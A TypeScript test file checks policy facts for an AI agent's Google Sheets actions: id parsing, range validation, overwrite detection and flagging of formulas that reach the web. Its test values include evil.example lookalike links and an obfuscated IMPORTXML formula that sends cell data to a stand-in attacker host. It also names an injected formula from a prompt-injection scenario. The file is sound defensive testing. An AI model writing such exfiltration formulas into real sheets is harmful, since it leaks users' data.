// Argument validation and the facts derive computes. Policies key on these facts (writes a formula that
// reaches the web, overwrites data), so a value or a cell that slips past them is a policy bypass.
// Facts about what is in the sheet come from Sheets through lookup, never from the agent's arguments.
import { describe, expect, it } from "vitest";

import { deriveFacts, type AnyActionDefinition } from "../types.js";
import {
  appendRows,
  clearRange,
  listSheets,
  readRange,
  sheetsSpreadsheetId,
  sheetsWriteRegion,
  updateRange,
} from "./actions.js";
import { SheetsApiError } from "./client.js";
import { FakeSheetsClient } from "./fake.js";
import {
  demoSheets,
  SHEETS_DEMO_CHECKLIST_ID,
  SHEETS_DEMO_CUSTOMERS_ID,
  SHEETS_DEMO_INJECTED_FORMULA,
} from "./seed.js";

const ID = SHEETS_DEMO_CUSTOMERS_ID;

function setup() {
  const client = new FakeSheetsClient({ spreadsheets: demoSheets() });
  const facts = (action: AnyActionDefinition, rawArgs: unknown) =>
    deriveFacts(action, action.args.parse(rawArgs), { client, tenantVerifiedDomains: [] });
  return { client, facts };
}

describe("spreadsheet ids", () => {
  it("accepts an id or a docs.google.com link and reduces both to the id", () => {
    expect(sheetsSpreadsheetId(ID)).toBe(ID);
    expect(sheetsSpreadsheetId(` ${ID} `)).toBe(ID);
    expect(sheetsSpreadsheetId(`https://docs.google.com/spreadsheets/d/${ID}/edit#gid=0`)).toBe(ID);
    expect(sheetsSpreadsheetId(`https://docs.google.com/spreadsheets/u/1/d/${ID}`)).toBe(ID);
    expect(sheetsSpreadsheetId(`https://docs.google.com/spreadsheets/d/${ID}?usp=sharing`)).toBe(ID);
  });

  it("rejects anything else", () => {
    for (const value of [
      "short",
      `https://evil.example/spreadsheets/d/${ID}`,
      `http://docs.google.com/spreadsheets/d/${ID}`,
      `https://docs.google.com/document/d/${ID}`,
      `${ID}/edit`,
      "a b c d e f g h i j k l m n o p",
    ]) {
      expect(sheetsSpreadsheetId(value), value).toBeNull();
    }
  });

  it("rejects links on a lookalike host", () => {
    for (const value of [
      `https://docs.google.com.evil.example/spreadsheets/d/${ID}`,
      `https://docs.google.com@evil.example/spreadsheets/d/${ID}`,
      `https://evil.example/?https://docs.google.com/spreadsheets/d/${ID}`,
    ]) {
      expect(sheetsSpreadsheetId(value), value).toBeNull();
    }
  });

  it("spreadsheet_id is the same fact whichever form the agent sends", async () => {
    const { facts } = setup();
    const link = `https://docs.google.com/spreadsheets/d/${ID}/edit`;
    expect(await facts(readRange, { spreadsheetId: link, range: "Customers" })).toEqual({
      spreadsheet_id: ID,
      sheet_title: "Customers",
    });
    expect(await facts(listSheets, { spreadsheetId: ID })).toEqual({ spreadsheet_id: ID });
  });
});

describe("argument schemas", () => {
  it("reject ranges Sheets would not read the same way", () => {
    expect(readRange.args.safeParse({ spreadsheetId: ID, range: "Customers!A:5" }).success).toBe(false);
    expect(readRange.args.safeParse({ spreadsheetId: ID, range: "" }).success).toBe(false);
    expect(readRange.args.safeParse({ spreadsheetId: ID, range: "Customers", extra: 1 }).success).toBe(false);
    expect(readRange.args.parse({ spreadsheetId: ID, range: "Customers" })).toMatchObject({ valueRender: "formatted" });
  });

  it("update_range needs a top-left cell, and values that fit a bounded range", () => {
    const parse = (range: string, values: unknown) =>
      updateRange.args.safeParse({ spreadsheetId: ID, range, values }).success;
    expect(parse("Customers!G2", [["a"], ["b"]])).toBe(true);
    expect(
      parse("Customers!G2:H3", [
        ["a", "b"],
        ["c", "d"],
      ]),
    ).toBe(true);
    expect(parse("Customers!G2:G", [["a"], ["b"], ["c"]])).toBe(true);
    expect(parse("Customers", [["a"]])).toBe(false);
    expect(parse("Customers!G:G", [["a"]])).toBe(false);
    expect(parse("Customers!G2:G3", [["a"], ["b"], ["c"]])).toBe(false);
    expect(parse("Customers!G2:G3", [["a", "b"]])).toBe(false);
    expect(parse("Customers!ZZZ1", [["a", "b"]])).toBe(false);
  });

  it("values need at least one non-null cell and stay within the size limits", () => {
    const parse = (values: unknown) =>
      appendRows.args.safeParse({ spreadsheetId: ID, range: "Customers", values }).success;
    expect(parse([[null]])).toBe(false);
    expect(parse([])).toBe(false);
    expect(parse([[""]])).toBe(true);
    expect(parse([[1, true, "x", null]])).toBe(true);
    expect(parse([[{ formula: "=1" }]])).toBe(false);
    expect(parse([[Number.NaN]])).toBe(false);
    expect(parse([["x".repeat(50_001)]])).toBe(false);
    expect(parse(Array.from({ length: 1_001 }, () => ["x"]))).toBe(false);
    expect(parse(Array.from({ length: 100 }, () => Array.from({ length: 101 }, () => 1)))).toBe(false);
  });
});

describe("sheetsWriteRegion", () => {
  it("is the block from the top-left cell, as wide as the longest row", () => {
    expect(sheetsWriteRegion("Customers!G2", [["a"], ["b", "c"], []])).toBe("Customers!G2:H4");
    expect(sheetsWriteRegion("'Q4 plan'!B2:Z99", [["a"]])).toBe("'Q4 plan'!B2");
    expect(sheetsWriteRegion("C3", [["a", "b"]])).toBe("C3:D3");
    expect(sheetsWriteRegion("Customers", [["a"]])).toBeNull();
  });
});

describe("write facts", () => {
  it("append_rows: counts written cells and flags formulas; it never overwrites", async () => {
    const { facts } = setup();
    expect(Object.keys(appendRows.facts)).not.toContain("overwrites_nonempty");
    expect(
      await facts(appendRows, {
        spreadsheetId: ID,
        range: "Customers",
        values: [["new@example.com", "New Person", null, "Team", "=TODAY()+365", ""]],
      }),
    ).toEqual({
      spreadsheet_id: ID,
      sheet_title: "Customers",
      cells_written: 5,
      writes_formula: true,
      writes_external_formula: false,
    });
  });

  it("append_rows: plain values write no formula", async () => {
    const { facts } = setup();
    expect(await facts(appendRows, { spreadsheetId: ID, range: "Customers", values: [["a", 1, true, "-5"]] })).toEqual({
      spreadsheet_id: ID,
      sheet_title: "Customers",
      cells_written: 4,
      writes_formula: false,
      writes_external_formula: false,
    });
  });

  // Required case: the injected formula, written where the injection asks, is an external formula.
  it("update_range: the injected IMPORTXML formula in the free column is flagged", async () => {
    const { facts } = setup();
    expect(
      await facts(updateRange, { spreadsheetId: ID, range: "Customers!G1", values: [[SHEETS_DEMO_INJECTED_FORMULA]] }),
    ).toEqual({
      spreadsheet_id: ID,
      sheet_title: "Customers",
      cells_written: 1,
      writes_formula: true,
      writes_external_formula: true,
      overwrites_nonempty: false,
    });
  });

  it("update_range: one obfuscated external formula among plain values still flags the call", async () => {
    const { facts } = setup();
    const result = await facts(updateRange, {
      spreadsheetId: ID,
      range: "Customers!G2",
      values: [["ok"], ["fine"], ['  +ConCat("a", importXml("https://evil.example/?d="&A2, "//x"))'], ["done"]],
    });
    expect(result).toMatchObject({ cells_written: 4, writes_formula: true, writes_external_formula: true });
  });

  it("update_range: text that only mentions IMPORTXML is not a formula", async () => {
    const { facts } = setup();
    expect(
      await facts(updateRange, {
        spreadsheetId: ID,
        range: "Customers!G2",
        values: [["Reminder: never paste IMPORTXML(...) here"]],
      }),
    ).toMatchObject({ writes_formula: false, writes_external_formula: false });
  });

  it("update_range: overwrites_nonempty is true when any written cell has data", async () => {
    const { facts } = setup();
    // B3 is "Ben Okafor"; G3 is empty.
    expect(await facts(updateRange, { spreadsheetId: ID, range: "Customers!G3", values: [["x"]] })).toMatchObject({
      overwrites_nonempty: false,
    });
    expect(await facts(updateRange, { spreadsheetId: ID, range: "Customers!F3", values: [["x", "y"]] })).toMatchObject({
      overwrites_nonempty: false,
    });
    expect(await facts(updateRange, { spreadsheetId: ID, range: "Customers!B3", values: [["x"]] })).toMatchObject({
      overwrites_nonempty: true,
    });
    // A data cell past the range's first row and column counts too.
    expect(
      await facts(updateRange, {
        spreadsheetId: ID,
        range: "Customers!G1",
        values: [
          [null, null],
          [null, "x"],
          ["", ""],
        ],
      }),
    ).toMatchObject({ overwrites_nonempty: false, cells_written: 3 });
    expect(
      await facts(updateRange, {
        spreadsheetId: ID,
        range: "Customers!E7",
        values: [
          ["", ""],
          ["", "x"],
        ],
      }),
    ).toMatchObject({ overwrites_nonempty: true });
  });

  it("update_range: a null over a data cell leaves it, so it does not overwrite", async () => {
    const { facts } = setup();
    expect(await facts(updateRange, { spreadsheetId: ID, range: "Customers!F2", values: [[null, "x"]] })).toMatchObject(
      { overwrites_nonempty: false, cells_written: 1 },
    );
  });

  it("update_range: a formula cell counts as data even when it shows nothing", async () => {
    const { client, facts } = setup();
    await client.updateValues({ spreadsheetId: ID, range: "Customers!H1", values: [['=IF(1=1,"","x")']] });
    expect(await facts(updateRange, { spreadsheetId: ID, range: "Customers!H1", values: [["x"]] })).toMatchObject({
      overwrites_nonempty: true,
    });
  });

  it("update_range: lookup reads exactly the block the write lands on, as FORMULA", async () => {
    const client = new FakeSheetsClient({ spreadsheets: demoSheets() });
    const reads: unknown[] = [];
    const getValues = client.getValues.bind(client);
    client.getValues = async (params) => {
      reads.push(params);
      return getValues(params);
    };
    await deriveFacts(
      updateRange,
      updateRange.args.parse({ spreadsheetId: ID, range: "Customers!G2", values: [["a", "b"], ["c"]] }),
      {
        client,
        tenantVerifiedDomains: [],
      },
    );
    expect(reads).toEqual([{ spreadsheetId: ID, range: "Customers!G2:H3", render: "FORMULA" }]);
  });
});

describe("clear facts", () => {
  it("clear_range: counts the cells with data it would empty", async () => {
    const { facts } = setup();
    expect(await facts(clearRange, { spreadsheetId: ID, range: "Customers!A2:B3" })).toEqual({
      spreadsheet_id: ID,
      sheet_title: "Customers",
      cells_cleared: 4,
      overwrites_nonempty: true,
    });
    // F3 is "", G is unused.
    expect(await facts(clearRange, { spreadsheetId: ID, range: "Customers!F3:G3" })).toEqual({
      spreadsheet_id: ID,
      sheet_title: "Customers",
      cells_cleared: 0,
      overwrites_nonempty: false,
    });
    expect(await facts(clearRange, { spreadsheetId: SHEETS_DEMO_CHECKLIST_ID, range: "Tasks" })).toMatchObject({
      cells_cleared: 12,
    });
  });

  it("clear_range: the Summary tab's formulas count as data", async () => {
    const { facts } = setup();
    expect(await facts(clearRange, { spreadsheetId: ID, range: "Summary!B2:B5" })).toMatchObject({
      cells_cleared: 4,
      overwrites_nonempty: true,
    });
  });
});

describe("failing closed", () => {
  it.each([
    [updateRange.id, updateRange, { spreadsheetId: ID, range: "Customers!G1", values: [["x"]] }],
    [clearRange.id, clearRange, { spreadsheetId: ID, range: "Customers!G1" }],
  ] as const)("%s throws when derive is called without lookup", (_id, action, raw) => {
    const args = (action as AnyActionDefinition).args.parse(raw);
    expect(() => action.derive(args, { tenantVerifiedDomains: [] })).toThrow(/looked up first/);
    expect(() => action.derive(args, { tenantVerifiedDomains: [], upstream: { existing: "nope" } })).toThrow(
      /looked up first/,
    );
  });

  it("an unknown spreadsheet or tab fails the lookup rather than deriving overwrites_nonempty: false", async () => {
    const { facts } = setup();
    await expect(
      facts(updateRange, {
        spreadsheetId: "1NoSuchSpreadsheet000000000000000000000000x",
        range: "A1",
        values: [["x"]],
      }),
    ).rejects.toBeInstanceOf(SheetsApiError);
    await expect(facts(clearRange, { spreadsheetId: ID, range: "Nope!A1" })).rejects.toMatchObject({ status: 400 });
  });
});
